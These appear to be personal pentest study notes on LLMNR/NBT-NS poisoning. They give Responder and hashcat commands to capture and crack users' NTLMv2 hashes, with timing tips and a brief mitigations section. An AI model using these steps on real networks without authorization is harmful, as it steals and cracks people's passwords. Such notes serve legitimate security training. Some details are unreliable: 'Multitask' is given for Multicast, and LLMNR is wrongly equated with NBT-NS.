# LLMNR (Link Local Multitask Name Resolution) Poisoning Overview

Most popular and common attack. It is used to identify hosts when DNS fails to do so in the network. Also know as NBT-NS. When we intercept traffic in the network we are able to intercept a username and a hash (Man in the middle attack). 

![image.png](LLMNR%20(Link%20Local%20Multitask%20Name%20Resolution)%20Poiso/image.png)

Step 1 : Run responder, good time be run morning, after lunch when people are again connecting to the PC. We run responder and let it listen, and when it does sense this type it will grab the hash. 

```bash
sudo responder -I eth0 -dPv
```

Always when run make sure we are using the right NIC. 

![image.png](LLMNR%20(Link%20Local%20Multitask%20Name%20Resolution)%20Poiso/image%201.png)

Also be sure that all the checks are on, specially HTTP, SMB:

![image.png](LLMNR%20(Link%20Local%20Multitask%20Name%20Resolution)%20Poiso/image%202.png)

Step 2: Causing an event to occur pointing ourselves at responder. 

![image.png](LLMNR%20(Link%20Local%20Multitask%20Name%20Resolution)%20Poiso/image%203.png)

Step 3: Once it happens we are going to see a hash come through. 

![image.png](LLMNR%20(Link%20Local%20Multitask%20Name%20Resolution)%20Poiso/image%204.png)

Step 4: Crack the Hashes using a tool like hashcat. If the password is weak enough, we can crack it easily. Hashcat should be run on the main OS of the system. 

```bash
hashcat --help | grep NTLM 
#if we know what is our hash, we only need to check for the module code

sudo hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt
sudo hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt --show

#Options:
#add "-O" as the end on primary OS for it to run smother
#add "-r OneRule" to add rules
```

![image.png](LLMNR%20(Link%20Local%20Multitask%20Name%20Resolution)%20Poiso/image%205.png)

## Mitigations

Disable LLMNR and NBT-NS though group policy. 

If it cannot be disable best to do is to require Network Access Control and require strong user password. 

![image.png](LLMNR%20(Link%20Local%20Multitask%20Name%20Resolution)%20Poiso/image%206.png)